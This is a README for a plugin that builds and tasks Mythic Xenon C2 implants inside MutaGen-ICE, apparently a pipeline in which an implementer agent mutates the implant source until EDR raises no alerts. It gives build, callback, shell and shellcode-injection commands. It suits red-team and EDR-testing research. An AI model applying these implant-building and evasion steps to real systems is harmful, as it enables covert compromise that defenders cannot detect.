# mythic-xenon

Mythic integration plugin for MutaGen-ICE, targeting the **Xenon** agent with
the **httpx** C2 profile.

## Contents

| File | Purpose |
| --- | --- |
| `callback.py` | `mythic-xenon` / `mythic` callback plugin: queries Mythic's Hasura GraphQL API and detects new callbacks/sessions for `functionality_check`, and runs Xenon scenario commands through Mythic tasking for `c2_scenarios`. |
| `build_mythic_payload.py` | Builds a Xenon (httpx) payload through the Mythic REST/GraphQL API, polls until the build finishes, and optionally downloads the resulting exe/dll/shellcode. |
| `agent_compile.py` | Entry-point wrapper around `build_mythic_payload.py` (same role as AdaptixC2's `agent_compile.py`). |
| `mythic_common.py` | Shared helpers for the Mythic `start_c2.py` scripts; imported by both `mythic-xenon` and `mythic-nomadx`. |
| `requirements.txt` | Third-party Python dependencies for `callback.py` and `build_mythic_payload.py` (`python-dotenv`, `requests`). |
| `config.json` | Example MutaGen-ICE project config using the running Mythic/Xenon install. |
| `interfacing.md` | Notes about the Mythic API endpoints used. |

## Python dependencies

The callback plugin and build tool parse Mythic's `.env` file with
`python-dotenv`, and send multipart form uploads with `requests` instead of
hand-written parsers/encoders. Install its requirements into the repository
virtual environment:

```bash
uv pip install --python .venv/bin/python -r plugin/mythic-xenon/requirements.txt
# or: .venv/bin/python -m pip install -r plugin/mythic-xenon/requirements.txt
```

## Build tool

```bash
plugin/mythic-xenon/build_mythic_payload.py \
  --config /home/dobin/Downloads/agent_config.json \
  --callback-domain http://192.168.88.13:82 \
  --out dist/xenon_httpx.exe
```

Credentials default to `MYTHIC_ADMIN_USER`, `MYTHIC_ADMIN_PASSWORD`, and
`HASURA_SECRET` from the environment, falling back to `~/repos/mythic/.env`
(or `--env-file` / `MYTHIC_ENV_FILE`).

Useful options:

```bash
plugin/mythic-xenon/build_mythic_payload.py --help
plugin/mythic-xenon/build_mythic_payload.py \
  --config /home/dobin/Downloads/agent_config.json \
  --callback-domain http://192.168.88.13:82 \
  --output-type shellcode \
  --commands whoami,ls,download \
  --filename xenon_shellcode \
  --out dist/xenon_httpx.bin
```

The `--config` file must be a single httpx agent variation with top-level
`name`, `get`, and `post` keys (for example `~/Downloads/agent_config.json`).
Do not pass `httpx/c2_code/config.json` or `agent_configs.json`.

### Building modified Xenon source

For MutaGen-ICE experiments, pass the worktree's Xenon `agent_code` tree with
`--source`. The tool copies it into the host-mounted Mythic service directory
during the build and restores the original directory afterwards:

```bash
plugin/mythic-xenon/agent_compile.py \
  --source xenon/agent_code \
  --install-dir /home/dobin/repos/mythic/InstalledServices/xenon/xenon/agent_code \
  --config /home/dobin/Downloads/agent_config.json \
  --callback-domain http://192.168.88.13:82 \
  --out dist/xenon_httpx.exe
```

Use `--keep-source` to leave the synced source in place instead of restoring
it. When `--source` is omitted, the existing Mythic service source is used.
When `--commands` is omitted, the builder defaults to
`shell,spawnto,inject_shellcode` so the example scenarios are included in the
agent.

## Starting the C2 server

Start Mythic and configure the `httpx` profile listener in the background:

```bash
.venv/bin/python plugin/mythic-xenon/start_c2.py
# if Docker requires root:
.venv/bin/python plugin/mythic-xenon/start_c2.py --sudo
```

The script starts the Mythic core containers, the installed `httpx` profile and
the `xenon` service with `mythic-cli`, and ensures the `httpx` profile config
(`InstalledServices/httpx/.../config.json`) has a listener matching the callback
domain from `build_command` (default `http://192.168.88.13:82`). Use
`--status` / `--stop` to inspect or stop the profile/agent services.
`--mythic-dir` or `MYTHIC_DIR` can override the default `~/repos/mythic`
location.

## Callback plugin

`functionality_check.callback` options:

| Option | Default | Meaning |
| --- | --- | --- |
| `type` | — | `mythic-xenon` (or alias `mythic`). |
| `hasura_url` | `http://127.0.0.1:8080/v1/graphql` | Mythic Hasura GraphQL endpoint. |
| `hasura_secret` | `HASURA_SECRET` / `~/repos/mythic/.env` | Hasura admin secret (`x-hasura-admin-secret`). |
| `base_url` | `https://127.0.0.1:7443` | Mythic API URL (accepted for config compatibility). |
| `verify_tls` | `false` | Verify TLS certs when Hasura is HTTPS. |
| `request_timeout_s` | `10` | Per-request timeout. |
| `operation_id` | unset | Optional Mythic operation ID filter. |
| `payload_type` | unset (`xenon` in example config) | Optional payload type filter. |
| `timeout_s` | `30` | How long to wait for a new callback. |
| `poll_interval_s` | `1` | Polling interval. |

The plugin never queries crypto key columns; returned callback dictionaries
only contain identity/telemetry fields plus `payload_uuid` and `payload_type`.

## Scenarios

Configured in `plugin/mythic-xenon/config.json` under `c2_scenarios`. Scenario
`commands` use Xenon command syntax and are executed through Mythic's tasking
API (`/api/v1.4/create_task_webhook`). The plugin resolves the callback's
display ID, creates the task, then polls the Hasura `task` table until it is
complete and decodes the task's `response_text` entries (Mythic returns them
base64-encoded).

| Scenario command | Notes |
| --- | --- |
| `shell <command...>` | Tasks Xenon's `shell` command with `{"command": "<command>"}`. |
| `spawnto <process>` | Tasks Xenon's `spawnto` command with `{"path": "<process>"}`. Also accepts `-path`/`--path`. Xenon appends the basename to `C:\Windows\System32` or `SysWOW64`, so use a basename such as `svchost.exe`. |
| `inject <local-file>` | Uploads the shellcode file with `/api/v1.4/task_upload_file_webhook`, then tasks Xenon's `inject_shellcode` command with the uploaded file ID (`parameter_group_name: "Existing"`). Also accepts `inject_shellcode` and `-File`/`--file`/`-f`. |

### Local program execution (`local_program_execution`)

1. `shell tasklist.exe` — runs `tasklist.exe` through Xenon's `shell` command.

Expectation: command output contains `Image Name` and `tasklist.exe`, and
DetonatorAgent reports no EDR alerts during the full scenario runtime.

### Inject (`inject`)

1. `spawnto StartMenuExperience.exe` — sets Xenon's spawn-to process used by `inject_shellcode`.
2. `inject /home/dobin/repos/Mutagen-ICE/data/shellcodes/print_message.bin` —
   uploads the shared `print_message` shellcode and injects it through Xenon's
   `inject_shellcode` command.

Expectation: both commands complete successfully and DetonatorAgent reports no
EDR alerts during the full scenario runtime. The `print_message` shellcode
writes to the injected process's stdout, which Xenon's `inject_shellcode` does
not reliably capture/return through Mythic task output (the task completes
successfully with empty agent output), so no output substring is asserted.

## Example config

`config.json` uses:
- source: `/home/dobin/repos/mythic/InstalledServices/xenon/xenon/agent_code`
- work tree (isolated from other projects): `projects/mythic_xenon_verify/`
- build: `plugin/mythic-xenon/agent_compile.py` with `--source .` and `--commands shell,spawnto,inject_shellcode` (Xenon only compiles selected commands; `inject_shellcode` pulls in its `inline_execute` dependency automatically)
- output: `dist/xenon_httpx.exe`
- callback detection: `type: "mythic-xenon"`, `payload_type: "xenon"`
- scenarios: `local_program_execution` (`shell`) and `inject` (`spawnto` + `inject_shellcode`)

The worktree's `agent_code` directory is synced to Mythic's mounted Xenon
service directory for each build and restored afterwards, so source edits made
by the implementer agent are what gets compiled into each candidate payload.

Run with:

```bash
python -m mutagen_ice.cli init plugin/mythic-xenon/config.json
python -m mutagen_ice.cli run plugin/mythic-xenon/config.json
```
